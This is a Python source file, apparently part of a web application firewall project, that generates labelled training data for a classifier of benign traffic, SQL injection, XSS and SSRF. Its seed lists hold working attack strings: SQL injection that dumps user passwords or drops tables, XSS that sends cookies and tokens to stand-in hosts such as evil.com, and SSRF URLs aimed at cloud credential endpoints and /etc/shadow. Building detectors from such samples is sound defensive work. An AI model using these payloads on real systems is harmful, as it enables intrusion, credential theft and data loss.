"""
ZoroWAF - Security Training Dataset Generator
Generates curated multi-class training data for:
- BENIGN (Normal web traffic, queries, JSON, forms)
- SQLI (SQL Injection variations)
- XSS (Cross-Site Scripting variations)
- SSRF (Server-Side Request Forgery variations)
"""
import random
from typing import List, Tuple, Dict

BENIGN_SAMPLES = [
    # Search & standard queries
    "apple iphone 15 pro max 256gb",
    "best mechanical keyboard for coding",
    "how to implement jwt authentication in fastapi",
    "machine learning tutorial for beginners",
    "data structures and algorithms roadmap",
    "weather forecast new york tomorrow",
    "nike air force 1 white size 10",
    "order tracking number AB92817294US",
    "filter by price: min=50&max=200&category=books",
    "search?q=machine+learning+papers&year=2024",
    "SELECT category from navigation bar",
    "what is the difference between sql and nosql?",
    "learn how to prevent cross-site scripting attacks",
    "where can i find internal documentation?",
    # User profiles & form submissions
    "John Doe",
    "O'Connor",  # Benign apostrophe
    "Mary-Jane Watson",
    "Dr. Robert Smith, Ph.D.",
    "john.doe@example.com",
    "support+urgent@techcompany.io",
    "Suite 400, 742 Evergreen Terrace, Springfield, OR 97477",
    "+1 (555) 234-5678",
    "Software Engineer with 4 years experience in Python and Go.",
    "User updated profile status to: 'Working on exciting project!'",
    "Welcome to our platform! Please read the terms of service.",
    # Technical & JSON fragments
    '{"status": "success", "code": 200, "data": {"items": [1, 2, 3]}}',
    '{"username": "dev_alex", "theme": "system", "email_alerts": true}',
    '{"query": "products", "filter": {"active": true, "stock_gt": 0}}',
    '{"id": "usr_99a8b7c6", "role": "editor", "assigned_tickets": [101, 104]}',
    "application/json; charset=utf-8",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    # URLs and safe redirects
    "https://example.com/checkout/summary",
    "https://github.com/torvalds/linux",
    "https://docs.python.org/3/library/urllib.parse.html",
    "/api/v2/products?limit=25&offset=50&sort=created_at:desc",
    "/static/css/main.min.css?v=3.2.1",
    "/images/avatars/user_1029.png",
    # Normal math and benign code
    "total = price * quantity + tax",
    "x > 10 and y < 20",
    "print('Hello world!')",
    "git commit -m 'Fixed typo in login controller'",
    "version 1.4.2-beta released"
]

SQLI_SAMPLES = [
    # Classic tautologies
    "' OR '1'='1",
    "' OR 1=1 --",
    "admin' --",
    "admin' #",
    "' or 1=1#",
    "' or 'a'='a",
    "') or ('a'='a",
    '1" or "1"="1',
    '1 or 1=1',
    "1' OR '1'='1' /*",
    # UNION based attacks
    "' UNION SELECT null, null, null--",
    "' UNION SELECT 1, version(), user(), database()--",
    "' UNION SELECT null, username, password FROM users--",
    "-1 UNION SELECT 1, table_name FROM information_schema.tables--",
    "1 UNION ALL SELECT 1,2,3,4,5,6,schema_name FROM information_schema.schemata--",
    "') UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--",
    # Time-based blind SQLi
    "1' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)--",
    "'; WAITFOR DELAY '0:0:5'--",
    "1' AND pg_sleep(5)--",
    "1; SELECT pg_sleep(5);",
    "1' OR (SELECT*FROM(SELECT(SLEEP(10)))a)--",
    "1' AND (SELECT 2222 FROM (SELECT(BENCHMARK(5000000,MD5(0x41))))a)--",
    # Stacked queries & DDL
    "1; DROP TABLE users;--",
    "1'; EXEC xp_cmdshell('whoami');--",
    "1'; TRUNCATE TABLE logs;--",
    "1; INSERT INTO admins (username, password) VALUES ('hacker', 'pwned');--",
    # Error-based SQLi
    "1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--",
    "1' AND UPDATEXML(1, CONCAT(0x7e, (SELECT user())), 1)--",
    # Obfuscation & bypass variations
    "1'/**/OR/**/1=1/**/--",
    "1' %2b (SELECT 1) %2b '",
    "1' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--",
    "admin' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>80--"
]

XSS_SAMPLES = [
    # Script tag injection
    "<script>alert('XSS')</script>",
    "<script>alert(document.cookie)</script>",
    "<script src='http://evil.com/payload.js'></script>",
    "<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    # Event handler injection
    "<img src=x onerror=alert(1)>",
    "<img src='invalid' onerror='prompt(document.domain)'>",
    "<svg onload=alert('XSS')>",
    "<svg/onload=confirm(1)>",
    "<body onload=alert('Pwned')>",
    "<iframe src='javascript:alert(1)'></iframe>",
    "<details open ontoggle=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<video><source onerror='javascript:alert(1)'></video>",
    # Attribute breakout
    "\"><script>alert(1)</script>",
    "';alert('XSS');//",
    "\" onmouseover=\"alert('XSS')\" \"",
    "test\"><svg/onload=alert`1`>",
    "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/'/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
    # Pseudo protocols
    "<a href='javascript:alert(1)'>Click here for prize</a>",
    "<a href=\"javascript:void(fetch('http://evil.site/?key='+localStorage.getItem('token')))\">Link</a>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    # Modern DOM / template injection
    "{{constructor.constructor('alert(1)')()}}",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    "<object data='javascript:alert(1)'>"
]

SSRF_SAMPLES = [
    # Cloud Metadata (AWS / Azure / GCP)
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data",
    "http://169.254.169.254/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    # Localhost & Loopback addresses
    "http://127.0.0.1:8080/admin",
    "http://localhost:3000/api/internal",
    "http://0.0.0.0:6379/",
    "http://127.0.0.1:22",
    "http://[::1]:8080/metrics",
    "http://localhost:9200/_cat/indices",
    # Alternate IP representations
    "http://0x7f.0.0.1:8000/internal",
    "http://2130706433:80/secret",
    "http://017700000001:8080/",
    "http://127.1:80/",
    # Alternate protocols
    "file:///etc/passwd",
    "file:///c:/windows/win.ini",
    "file:///etc/shadow",
    "file:///proc/self/environ",
    "gopher://127.0.0.1:6379/_flushall",
    "dict://127.0.0.1:11211/stat",
    "sftp://127.0.0.1:22",
    # Private RFC1918 subnets
    "http://10.0.0.1:8080/api/config",
    "http://192.168.1.1/admin.html",
    "http://172.16.0.2:5000/internal/keys",
    "http://10.244.0.5:8080/v1/metrics",
    "http://consul.internal:8500/v1/kv/"
]

def generate_augmented_dataset(target_count_per_class: int = 500) -> Tuple[List[str], List[str]]:
    """
    Augments base seeds with realistic mutations, casing, and parameter wrappers.
    Returns (texts, labels).
    """
    random.seed(42)
    texts: List[str] = []
    labels: List[str] = []

    # 1. Augment BENIGN
    for sample in BENIGN_SAMPLES:
        texts.append(sample)
        labels.append("BENIGN")
    
    benign_params = ["user", "id", "search", "category", "lang", "redirect_to", "email", "address"]
    while sum(1 for l in labels if l == "BENIGN") < target_count_per_class:
        base = random.choice(BENIGN_SAMPLES)
        mutations = [
            f"{random.choice(benign_params)}={base}",
            f'{{"{random.choice(benign_params)}": "{base}"}}',
            f"/view/{random.randint(100, 99999)}?detail={base.replace(' ', '+')}",
            f"{base} {random.randint(1, 1000)}",
            f"Note: {base}"
        ]
        chosen = random.choice(mutations)
        texts.append(chosen)
        labels.append("BENIGN")

    # 2. Augment SQLI
    for sample in SQLI_SAMPLES:
        texts.append(sample)
        labels.append("SQLI")
    
    while sum(1 for l in labels if l == "SQLI") < target_count_per_class:
        base = random.choice(SQLI_SAMPLES)
        mutations = [
            f"id={base}",
            f"username=admin&pass={base}",
            f'{{"filter": "{base}"}}',
            f"/api/v1/users/{base}",
            base.upper() if random.random() > 0.5 else base.lower(),
            base.replace(" ", "/**/") if " " in base else f"{base} --",
            f"10 {base}"
        ]
        texts.append(random.choice(mutations))
        labels.append("SQLI")

    # 3. Augment XSS
    for sample in XSS_SAMPLES:
        texts.append(sample)
        labels.append("XSS")

    while sum(1 for l in labels if l == "XSS") < target_count_per_class:
        base = random.choice(XSS_SAMPLES)
        mutations = [
            f"q={base}",
            f"comment={base}&author=Anonymous",
            f'{{"html_content": "{base}"}}',
            f"<b>Hello</b>{base}",
            f"value=\"{base}\"",
            base.replace("alert", "confirm") if "alert" in base else f"<p>{base}</p>",
            f"{base}<!-- test -->"
        ]
        texts.append(random.choice(mutations))
        labels.append("XSS")

    # 4. Augment SSRF
    for sample in SSRF_SAMPLES:
        texts.append(sample)
        labels.append("SSRF")

    ssrf_params = ["url", "target", "webhook", "fetch_url", "avatar_url", "proxy", "uri", "image_src"]
    while sum(1 for l in labels if l == "SSRF") < target_count_per_class:
        base = random.choice(SSRF_SAMPLES)
        param = random.choice(ssrf_params)
        mutations = [
            f"{param}={base}",
            f'{{"callback_url": "{base}"}}',
            f"/proxy?url={base}",
            f"preview_url={base}&format=png",
            base.replace("http://", "https://") if base.startswith("http://") else base,
            f"{base}?token={random.randint(1000, 9999)}"
        ]
        texts.append(random.choice(mutations))
        labels.append("SSRF")

    return texts, labels

